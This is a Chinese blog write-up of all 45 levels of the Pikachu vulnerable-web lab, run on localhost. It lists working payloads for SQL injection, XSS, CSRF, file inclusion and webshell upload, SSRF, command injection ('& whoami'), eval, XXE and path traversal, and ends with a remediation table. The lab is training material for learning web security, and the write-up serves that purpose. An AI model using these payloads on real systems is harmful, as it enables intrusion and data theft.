---
title: Pikachu 靶场 45 关全量通关记录：从 3 关到 45/45
date: 2026-11-28 12:30:00
categories: 安全
tags:
  - Pikachu
  - Web安全
  - 靶场
  - 渗透测试
  - SQL注入
  - XSS
---

11 月 8 日那篇《笑脸漏洞与 Pikachu 靶场通关》里，我只真正打通了 3 关：字符型 SQL 注入的 `or 1=1`、`union select`，以及反射型 XSS。之后把剩下的关卡补齐了——**45 个用例全部 PASS，覆盖 16 类漏洞**。

这篇是完整记录：环境、45 关的 payload 索引、关键关卡的过程，以及修复清单。所有测试都在本机 `127.0.0.1` 的自建靶场完成，未对任何未授权主机发起请求。

> 说明：全部 49 张截图已上传到仓库，本文引用其中 7 张关键截图；48 页 PDF 与 results.json 见文末附件。

---

## 0. 结果与环境

| 项目 | 结果 |
|---|---|
| 通关 | **45/45 PASS** |
| 覆盖 | 暴力破解、SQL 注入、XSS、CSRF、越权、文件包含、文件上传、目录遍历、信息泄露、SSRF、RCE、反序列化、XXE、URL 跳转、不安全下载 |
| 证据 | `results.json`（45 条 `ok:true`）+ 49 张编号截图 |
| 完整 PDF | [pikachu_walkthrough.pdf](/files/pikachu45/pikachu_walkthrough.pdf) |
| 原始结果 | [results.json](/files/pikachu45/results.json) |

环境：

```text
Windows 11
PHP 7.3.4（内置服务器，127.0.0.1:8087）
MySQL 5.7.26（127.0.0.1:3306）
Pikachu 源码：D:\deepseek\www\pikachu
```

启动命令（注意 PHP 的 `-d` 必须写在 `-S` 前面，否则不生效）：

```powershell
D:\phpstudy_pro\Extensions\MySQL5.7.26\bin\mysqld.exe --no-defaults --datadir=D:\deepseek\tmp\mysql\data --port=3306 --bind-address=127.0.0.1
D:\phpstudy_pro\Extensions\php\php7.3.4nts\php.exe -d session.save_path=D:\deepseek\tmp\sess -d upload_tmp_dir=D:\deepseek\tmp\upload -d allow_url_include=On -d display_errors=On -S 127.0.0.1:8087 -t D:\deepseek\www
```

浏览器打开 <http://127.0.0.1:8087/pikachu/> 即可。

---

## 1. 45 关索引

### 暴力破解（4 关）

| # | 关卡 | 关键操作 / 结果 |
|---|---|---|
| 01 | 表单爆破 | `POST bf_form.php`，`admin/123456`，第 4 次成功 |
| 02 | 前端验证码 | 直接 POST，跳过 JS 校验 |
| 03 | 服务端验证码 | 先 GET `inc/showvcode.php`，从 Cookie `bf[vcode]` 读明文验证码 |
| 04 | token | 每次 GET 取隐藏 token，再带 token 提交 |

### SQL 注入（11 关）

| # | 关卡 | 关键操作 / 结果 |
|---|---|---|
| 05 | 数字型 | `id=1 union select user(),version() #` |
| 06 | 字符型 | `name=' union select user(),version() #` |
| 07 | 搜索型 | `%' union select user(),version(),database() #` |
| 08 | xx 型 | `') union select user(),version() #` |
| 09 | 宽字节 | 发送原始字节 `\xdf' union select user(),version() #` |
| 10 | 布尔盲注 | `and 1=1/1=2` 二分猜出 `database()=pikachu` |
| 11 | 时间盲注 | `if(ascii(substr(database(),1,1))=112,sleep(2),0)`，实测 2.05s |
| 12 | insert 报错 | `updatexml(1,concat(0x7e,(select database())),1)` → `~pikachu` |
| 13 | update 二次注入 | 登录后 `sex=x',email=user() where username='lili' #` |
| 14 | HTTP Header | `User-Agent: x' or updatexml(...) or '` |
| 15 | delete | `id=1 or 1=1`，message 表清空 |

### XSS（10 关）

| # | 关卡 | 关键操作 / 结果 |
|---|---|---|
| 16 | 反射型 GET | `<img src=x onerror=alert(1)>` |
| 17 | 反射型 POST | 先 `post_login.php` 用 `admin/123456` 登录 |
| 18 | 存储型 | 留言板入库，刷新即触发 |
| 19 | DOM 型 | `'><img src=x onerror=...>` 拼进 `innerHTML` |
| 20 | DOM-X | `?text='><img src=x onerror=...>` + 点击链接 |
| 21 | 过滤 script | 改用 `<img onerror>` 绕过 |
| 22 | htmlspecialchars 单引号 | `' onclick='alert(1)` |
| 23 | href 输出 | `javascript:alert(1)` |
| 24 | JS 变量输出 | `';alert(1);//` |
| 25 | 盲打 | 留言入库，admin 登录后台时触发 |

### CSRF / 越权（5 关）

| # | 关卡 | 关键操作 / 结果 |
|---|---|---|
| 26 | CSRF GET | 攻击页放 `<img src="...csrf_get_edit.php?...">` |
| 27 | CSRF POST | 攻击页自动提交隐藏表单 |
| 28 | CSRF Token | 先发 bad token，再重新 GET 取新 token 立即提交 |
| 29 | 水平越权 | lucy 登录后访问 `op1_mem.php?username=kobe` |
| 30 | 垂直越权 | pikachu 登录后直接 POST `op2_admin_edit.php`（只校验登录，不校验级别） |

### 文件包含 / 上传（5 关）

| # | 关卡 | 关键操作 / 结果 |
|---|---|---|
| 31 | LFI | `fi_local.php?filename=../../../../Windows/win.ini` |
| 32 | RFI | 远程 `shell.txt`，`allow_url_include=On` |
| 33 | 客户端校验 | 直接传 `shell_client.php`，访问执行 |
| 34 | MIME 校验 | 文件名 `.php`，Content-Type 改成 `image/png` |
| 35 | getimagesize | PNG 头 + PHP 代码，上传后用 LFI 包含执行 |

### 其他（10 关）

| # | 关卡 | 关键操作 / 结果 |
|---|---|---|
| 36 | 目录遍历 | `dir_list.php?title=../../../../Windows/win.ini` |
| 37 | 信息泄露 | 源码注释 `<!-- 测试账号:lili/123456-->` |
| 38 | SSRF curl | `ssrf_curl.php?url=file:///C:/Windows/win.ini` |
| 39 | SSRF fgc | `ssrf_fgc.php?file=file:///C:/Windows/win.ini` |
| 40 | 命令拼接 | `ipaddress=127.0.0.1 & whoami` |
| 41 | eval | `txt=system('whoami');` |
| 42 | 反序列化 | `O:1:"S":1:{s:4:"test";s:N:"<img ...>";}` |
| 43 | XXE | 外部实体读 `file:///C:/Windows/win.ini` |
| 44 | URL 跳转 | `urlredirect.php?url=http://127.0.0.1:8098/landing.html` |
| 45 | 任意下载 | `execdownload.php?filename=../../../inc/config.inc.php` |

---

## 2. 几个关键关卡

### 2.1 数字型注入：一次 union 读到库用户和版本

```text
POST /vul/sqli/sqli_id.php
id=1 union select user(),version() #&submit=查询
```

`user()` 顶到 username 列，`version()` 顶到 email 列，页面直接回显 `root@localhost` 与 `5.7.26`。

![数字型 SQL 注入](/images/pikachu45/06_sqli_id.png)

### 2.2 宽字节注入：必须发原始 0xDF

源码先用 `mysqli_real_escape_string()` 转义，再执行 `set character_set_client=gbk`。如果只发 URL 编码后的 `%df`，会被二次编码；脚本里直接发原始字节：

```python
payload = b"\xdf' union select user(),version() #"
```

`0xDF` 和转义反斜杠 `0x5C` 组成一个 GBK 汉字，单引号逃逸出来。

### 2.3 垂直越权：后台入口校验了，编辑接口没校验

`op2_admin.php` 会检查 `$_SESSION['op2']['level']==1`，但 `op2_admin_edit.php` 只检查是否登录。用 level=2 的 `pikachu/000000` 登录后，直接 POST 编辑接口就能加管理员：

```text
username=op2pwn&password=123456&sex=male&phonenum=1&email=p@b.c&address=x&submit=1
```

![垂直越权新增用户](/images/pikachu45/31_op2.png)

### 2.4 图片马 + 文件包含

`getimagesize.php` 同时校验扩展名、MIME 和 `getimagesize()`，但校验通过后仍按原名存进 `uploads/YYYY/MM/DD/`。用 1x1 PNG 字节加 PHP 代码组成 `poly.png` 上传，再用 LFI 包含：

```text
/vul/fileinclude/fi_local.php?filename=../../unsafeupload/uploads/2026/11/22/<rand>.png&submit=1
```

![图片马上传与包含执行](/images/pikachu45/50_upload_poly_rce.png)

### 2.5 XXE：外部实体直接读文件

```xml
<?xml version="1.0"?>
<!DOCTYPE note [<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">]>
<note>&xxe;</note>
```

`simplexml_load_string($xml,'SimpleXMLElement',LIBXML_NOENT)` 解析后，win.ini 全文回显。

![XXE 读取 win.ini](/images/pikachu45/44_xxe.png)

### 2.6 盲打：payload 在管理员后台执行

`xss_blind.php` 入库前做了 SQL 转义，但 `admin.php` 输出时没有 HTML 编码。提交带 `onerror` 的留言后，管理员一打开后台就触发。

![盲打 payload 在后台执行](/images/pikachu45/26_xss_blind.png)

### 2.7 RCE：ping 参数拼接

```text
POST /vul/rce/rce_ping.php
ipaddress=127.0.0.1 & whoami&submit=1
```

页面 `<pre>` 里 ping 结果之后出现 `xiedaxian`。中文因 GBK 显示乱码，但命令回显可读。

![ping 命令拼接回显 whoami](/images/pikachu45/41_rce_ping.png)

### 2.8 任意文件下载：三级目录穿越

```text
GET /vul/unsafedownload/execdownload.php?filename=../../../inc/config.inc.php
```

从 `vul/unsafedownload/download/` 往上三级回到 `pikachu/`，拿到 693 字节的数据库配置源码。

---

![任意文件下载读取 config](/images/pikachu45/46_download.png)

### 2.9 反射型 XSS：输入被当成 HTML

`xss_reflected_get.php` 把 `message` 直接拼进 `<p class='notice'>who is {message}...</p>`，没有做 HTML 编码。payload 用 `document.body.insertAdjacentHTML` 在页面顶部画一条红条，证明脚本确实执行：

![反射型 XSS](/images/smiley-10c-xss.png)

---

## 3. 修复清单

| 成因 | 典型关卡 | 修复 |
|---|---|---|
| SQL 拼接 | 05–15 | 预处理 + 参数绑定；`ORDER BY`/表名用白名单 |
| 输出未编码 | 16–25 | 按上下文编码：HTML 用 `htmlspecialchars(ENT_QUOTES)`，JS 用 `json_encode` |
| 验证码/ token 设计缺陷 | 02–04 | 验证码只在服务端校验且一次性；token 绑定会话并校验来源 |
| 只校验登录、不校验权限 | 29–30 | 每个接口都做归属/角色校验 |
| 路径拼接 | 31、36、45 | 白名单映射；`realpath()` 后确认仍在基目录 |
| 信任客户端 | 33–35 | 服务端校验扩展名 + MIME + 图片内容；重命名；上传目录禁执行 |
| 危险函数 | 40–43 | 禁用 `eval`/`system`；`unserialize` 加签名与类白名单；XXE 禁用外部实体 |
| 服务端代请求 | 38–39 | 协议白名单 + 内网地址黑名单 |

---

## 4. 附：脚本与证据

- 自动化脚本：`pikachu_exploit.py`（45 个用例，逐个打印 PASS/FAIL）
- 原始结果：[results.json](/files/pikachu45/results.json)（45 条 `ok:true`）
- 完整 PDF：[pikachu_walkthrough.pdf](/files/pikachu45/pikachu_walkthrough.pdf)（48 页，含 49 张截图）
- 全部截图：[source/images/pikachu45](https://github.com/xiedaxian/xiedaxian.github.io/tree/main/source/images/pikachu45)（49 张）
- 早期三关记录：[笑脸漏洞与 Pikachu 靶场通关](/2026/11/08/vsftpd-smiley-poc-pikachu/)

三关到 45 关，最大的感受不是 payload 变多，而是**每一关都要能说清：输入从哪来、进了什么上下文、为什么这一行代码错了**。
